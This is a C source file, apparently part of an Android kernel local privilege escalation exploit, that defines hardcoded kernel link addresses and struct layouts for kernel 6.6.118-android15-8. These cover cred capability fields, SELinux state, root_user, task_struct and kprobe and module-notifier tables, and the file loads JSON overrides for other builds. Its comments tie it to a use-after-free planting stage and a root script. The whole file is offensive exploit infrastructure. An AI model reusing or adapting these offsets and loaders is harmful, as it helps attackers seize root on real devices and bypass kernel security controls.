/*
 * kernel_offsets.c - 内核偏移表的默认值与运行期覆盖
 *
 * 默认值 = 原来 kernel_offsets.h 里写死的数值（6.6.118-android15-8 ... 4k）。
 * 运行期可用 --config <path.sh> 传入的 .sh 里那段 JSON 覆盖，
 * 逻辑照抄 ghostlock 的 target.c（LOAD_U32 / LOAD_U64 + flat_json_get_*_or）。
 *
 * 与 ghostlock 的差别只有两处：
 *   1) 键名取本文件的变量名（KO_*），另兼容 profile 风格的小写键；
 *   2) 线性映射基址不在这里：它由 uaf_plant.c 的 calibrate_page_offset()
 *      现场测量，配置文件里的 P0_PAGE_OFFSET / P0_PHYS_OFFSET 键一律忽略。
 */

#include <ctype.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

#include "flat_json.h"
#include "kernel_offsets.h"
#include "patch_json.h"

/* ---- 链接地址（link-time kernel addresses） ---- */
uint64_t KO_TIMER_LINK      = UINT64_C(0xFFFFFFC0801A4688);
uint64_t KO_CRED_LINK       = UINT64_C(0xFFFFFFC0800E3DC0);
uint64_t KO_SELINUX_LINK    = UINT64_C(0xFFFFFFC08237B220);
uint64_t KO_USER_NS         = UINT64_C(0xFFFFFFC08214F450);
uint64_t KO_ROOT_USER       = UINT64_C(0xFFFFFFC08214F6E0);
uint64_t KO_GROUPS          = UINT64_C(0xFFFFFFC082150C40);
uint64_t KO_UCOUNTS         = UINT64_C(0xFFFFFFC0821511B0);
uint64_t KO_TASK_ALLOC_LINK = UINT64_C(0xFFFFFFC0800AB858);

uint64_t KO_TRACE_SYS_EXIT_LINK = UINT64_C(0);
uint32_t KO_TRACEPOINT_FUNCS_OFF = 0x48u;

uint64_t KO_LOAD_MODULE_LINK    = UINT64_C(0);
uint64_t KO_KPROBE_TABLE_LINK   = UINT64_C(0);

/* struct kprobe 字段偏移，和 analyzer 的默认值保持一致；JSON 有键时覆盖 */
uint32_t KO_KPROBE_ADDR_OFF = 0x28u;
uint32_t KO_KPROBE_LIST_OFF = 0x10u;
uint32_t KO_KPROBE_PRE_OFF  = 0x40u;

/* module_notify_list 截断：地址缺省 0（阶段关闭），偏移缺省同 analyzer */
uint64_t KO_MODULE_NOTIFY_LIST_LINK  = UINT64_C(0);
uint64_t KO_TRACE_MODULE_NOTIFY_LINK = UINT64_C(0);
uint32_t KO_NOTIFY_HEAD_OFF     = 0x40u;
uint32_t KO_NOTIFIER_NEXT_OFF   = 0x8u;

/* ---- task_struct / k_itimer 偏移 ---- */
uint32_t KO_TASK_CRED        = 0x820u;
uint32_t KO_TASK_STRUCT_SIZE = 0x12C0u;
uint32_t KO_CRED_UID         = 0x8u;
uint32_t KO_KITIMER_NODE     = 0x78u;
uint64_t KO_KITIMER_SIZE     = UINT64_C(0x108);
/* SKB_DATA_ALIGN(sizeof(struct skb_shared_info))，6.6/6.12 上为 0x180 */
uint32_t KO_SKB_SHINFO       = 0x180u;

/* ---- struct cred 布局 ---- */
uint32_t KO_CRED_SIZE         = 0xB8u;
uint32_t KO_CRED_CAP_INH      = 0x30u;
uint32_t KO_CRED_CAP_PERM     = 0x38u;
uint32_t KO_CRED_CAP_EFF      = 0x40u;
uint32_t KO_CRED_CAP_BSET     = 0x48u;
uint32_t KO_CRED_CAP_AMB      = 0x50u;
uint32_t KO_CRED_OFF_SECURITY = 0x80u;
uint32_t KO_CRED_OFF_USER     = 0x88u;
uint32_t KO_CRED_OFF_USER_NS  = 0x90u;
uint32_t KO_CRED_OFF_UCOUNTS  = 0x98u;
uint32_t KO_CRED_OFF_GROUPS   = 0xA0u;

/* ---- nezha 方法（kprobe 读寄存器）专用常量 ---- */
uint32_t KO_TIMER_ALLOC_PROBE_OFF = 0;              /* 0 = 不启用 kprobe 法 */
uint64_t KO_TIMER_ALLOC_FETCH_REG = UINT64_C(0);    /* 读寄存器 x0 */
uint64_t KO_LINK_GETPID           = UINT64_C(0xffffffc0801022a8);

/* 键名查找：先按变量名（KO_TIMER_LINK）找；找不到再按 profile 风格的小写键
 * （timer_link）找一次。两者都没有就返回 false，调用方保持默认值。 */
static bool ko_lookup_u64(const FlatJson *json, const char *name, uint64_t *out)
{
    if (flat_json_get_u64(json, name, out))
        return true;

    size_t len = strlen(name);
    char alias[64];
    if (len > 3 && strncmp(name, "KO_", 3) == 0 && len - 3 < sizeof(alias)) {
        size_t i;
        for (i = 3; i <= len; i++)   /* 含结尾 NUL */
            alias[i - 3] = (char)tolower((unsigned char)name[i]);
        return flat_json_get_u64(json, alias, out);
    }
    return false;
}

bool kernel_offsets_load_from_json(const char *json_text)
{
    FlatJson json;
    unsigned applied = 0;

    if (!json_text || !*json_text)
        return false;

    flat_json_init(&json);
    if (!flat_json_parse(&json, json_text, strlen(json_text))) {
        flat_json_destroy(&json);
        printf("[config] kernel_offsets: invalid JSON payload\n");
        return false;
    }

#define KO_LOAD_U32(name)                                                    \
    do {                                                                     \
        uint64_t value = 0;                                                  \
        if (ko_lookup_u64(&json, #name, &value)) {                           \
            if (value <= UINT64_C(0xFFFFFFFF)) {                             \
                name = (uint32_t)value;                                      \
                applied++;                                                   \
            } else {                                                         \
                printf("[config] %s out of u32 range, ignored\n", #name);    \
            }                                                                \
        }                                                                    \
    } while (0)

#define KO_LOAD_U64(name)                                                    \
    do {                                                                     \
        uint64_t value = 0;                                                  \
        if (ko_lookup_u64(&json, #name, &value)) {                           \
            name = value;                                                    \
            applied++;                                                       \
        }                                                                    \
    } while (0)


    /* 链接地址 */
    KO_LOAD_U64(KO_TIMER_LINK);
    KO_LOAD_U64(KO_CRED_LINK);
    KO_LOAD_U64(KO_SELINUX_LINK);
    KO_LOAD_U64(KO_USER_NS);
    KO_LOAD_U64(KO_ROOT_USER);
    KO_LOAD_U64(KO_GROUPS);
    KO_LOAD_U64(KO_UCOUNTS);
    KO_LOAD_U64(KO_TASK_ALLOC_LINK);
    KO_LOAD_U64(KO_TRACE_SYS_EXIT_LINK);
    KO_LOAD_U64(KO_LOAD_MODULE_LINK);
    KO_LOAD_U64(KO_KPROBE_TABLE_LINK);

    /* task_struct / k_itimer */
    KO_LOAD_U32(KO_TASK_CRED);
    KO_LOAD_U32(KO_TASK_STRUCT_SIZE);
    KO_LOAD_U32(KO_CRED_UID);
    KO_LOAD_U32(KO_KITIMER_NODE);
    KO_LOAD_U64(KO_KITIMER_SIZE);
    KO_LOAD_U32(KO_SKB_SHINFO);

    /* struct cred 布局 */
    KO_LOAD_U32(KO_CRED_SIZE);
    KO_LOAD_U32(KO_CRED_CAP_INH);
    KO_LOAD_U32(KO_CRED_CAP_PERM);
    KO_LOAD_U32(KO_CRED_CAP_EFF);
    KO_LOAD_U32(KO_CRED_CAP_BSET);
    KO_LOAD_U32(KO_CRED_CAP_AMB);
    KO_LOAD_U32(KO_CRED_OFF_SECURITY);
    KO_LOAD_U32(KO_CRED_OFF_USER);
    KO_LOAD_U32(KO_CRED_OFF_USER_NS);
    KO_LOAD_U32(KO_CRED_OFF_UCOUNTS);
    KO_LOAD_U32(KO_CRED_OFF_GROUPS);
    
    KO_LOAD_U32(KO_TRACEPOINT_FUNCS_OFF);
    KO_LOAD_U32(KO_KPROBE_ADDR_OFF);
    KO_LOAD_U32(KO_KPROBE_LIST_OFF);
    KO_LOAD_U32(KO_KPROBE_PRE_OFF);
    KO_LOAD_U64(KO_MODULE_NOTIFY_LIST_LINK);
    KO_LOAD_U64(KO_TRACE_MODULE_NOTIFY_LINK);
    KO_LOAD_U32(KO_NOTIFY_HEAD_OFF);
    KO_LOAD_U32(KO_NOTIFIER_NEXT_OFF);

    /* nezha / kprobe 法的数值项（文本项 KO_*_PROBE_NAME / FETCH_* 不读） */
    KO_LOAD_U32(KO_TIMER_ALLOC_PROBE_OFF);
    KO_LOAD_U64(KO_TIMER_ALLOC_FETCH_REG);
    KO_LOAD_U64(KO_LINK_GETPID);

#undef KO_LOAD_U32
#undef KO_LOAD_U64

    flat_json_destroy(&json);

    printf("[config] kernel_offsets: %u value(s) from JSON\n", applied);
    return true;
}

bool kernel_offsets_load_from_sh(const char *sh_path) {
    if (g_patch_json[0] != '\0') {
        printf("[config] kernel_offsets: g_patch_json already set, skip reading %s\n", (sh_path && *sh_path) ? sh_path : "(none)");
        return kernel_offsets_load_from_json(g_patch_json);
    }

    if (!sh_path || !*sh_path) return false;
    if (!load_patch_json_from_file(sh_path, g_patch_json, sizeof(g_patch_json))) {
        printf("[config] kernel_offsets: no JSON payload in %s\n", sh_path);
        return false;
    }
    strncpy(g_root_script_path, sh_path, sizeof(g_root_script_path) - 1);
    g_root_script_path[sizeof(g_root_script_path) - 1] = '\0';

    printf("[config] kernel_offsets: JSON payload %zu bytes from %s\n", strlen(g_patch_json), sh_path);
    return kernel_offsets_load_from_json(g_patch_json);
}
